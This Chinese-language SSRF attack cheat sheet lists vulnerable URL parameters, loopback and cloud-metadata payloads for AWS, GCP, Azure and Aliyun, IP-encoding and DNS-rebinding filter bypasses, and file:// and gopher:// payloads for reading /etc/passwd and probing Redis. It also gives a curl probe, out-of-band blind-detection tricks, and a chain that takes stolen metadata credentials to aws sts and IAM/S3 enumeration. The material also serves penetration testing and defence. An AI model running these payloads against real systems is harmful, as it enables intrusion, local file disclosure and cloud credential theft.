# SSRF（服务端请求伪造）

## 1. 入口点
- URL 参数：`url=` `uri=` `link=` `src=` `image=` `path=` `next=` `redirect=` `callback=` `proxy=` `fetch=` `file=` `domain=` `host=`
- 功能：URL 抓取、图片/头像下载、Webhook、导入远程文件、PDF 生成、网页预览、OAuth 头像、模板预览。

## 2. 内网与元数据 payload
- `http://127.0.0.1:80/`、`http://localhost/`、`http://[::1]/`、`http://0.0.0.0/`
- 数字 IP：`http://2130706433/`（127.0.0.1）、`http://0x7f000001/`、`http://017700000001/`
- DNS / 用户信息绕过：`http://127.0.0.1@example.com/`、`http://example.com@127.0.0.1/`
- 重定向：`http://attacker/302 -> target internal`
- 协议：`file:///etc/passwd`、`dict://127.0.0.1:6379/info`、`gopher://127.0.0.1:6379/_INFO`
- 云元数据：
  - AWS：`http://169.254.169.254/latest/meta-data/iam/security-credentials/`
  - AWS IMDSv2：PUT token `/latest/api/token`（`X-aws-ec2-metadata-token-ttl-seconds: 21600`）后带 `X-aws-ec2-metadata-token` 读取。
  - GCP：`http://metadata.google.internal/computeMetadata/v1/` + Header `Metadata-Flavor: Google`
  - Azure：`http://169.254.169.254/metadata/instance?api-version=2021-02-01` + Header `Metadata: true`
  - 阿里云：`http://100.100.100.200/latest/meta-data/`

## 3. 过滤绕过
- IP 表示：十进制、八进制、十六进制、IPv6 映射 `::ffff:127.0.0.1`、`[::1]`、`127.1`（短写）。
- 域名：
  - `localtest.me`、`127.0.0.1.nip.io`、`spoofed.burpcollaborator.net`
  - 重定向链、短链（bit.ly）
  - DNS rebinding（`rbndr.us`）：第一次解析公网、第二次 127.0.0.1
- URL 解析差异：`http://target.com%23@internal/`、`http://internal#@allowed.com`
- 协议限制：大小写 `HTTP://`、`file://`、`file:/`、`file:///`、`gopher://`、`jar:`、`netdoc:`、`expect:`。
- 黑名单关键字：`127.0.0.1` → `127.0.0.2`、`0.0.0.0`、`localhost`、`[::1]`、`@`、DNS 指向 127.0.0.1 的自有域名。

## 4. 盲打（无回显）
- 用 OOB DNS/HTTP：`http://<marker>.oob.example/`；`dig` 日志验证触发。
- 时间盲：`gopher://127.0.0.1:6379/_...` 或内网高延时端口。
- 响应差异：对比 `http://127.0.0.1:开放的端口`（存活时间/连接重置）与不存在端口来判断端口开放。

## 5. 命令与判据
- 探测命令：`curl -s "http://target/fetch?url=http://127.0.0.1:8080/"`；对照 `url=http://1.1.1.1/` 的响应长度/错误内容。
- 判据：响应含内网页面特征、file:// 返回 `/etc/passwd`、OOB 收到请求、元数据返回 `AccessKeyId`/`Token`。
- 元数据利用链：拿到临时凭据（`AccessKeyId` `SecretAccessKey` `Token`）→ `AWS_ACCESS_KEY_ID=... aws sts get-caller-identity` → 枚举 IAM/S3。
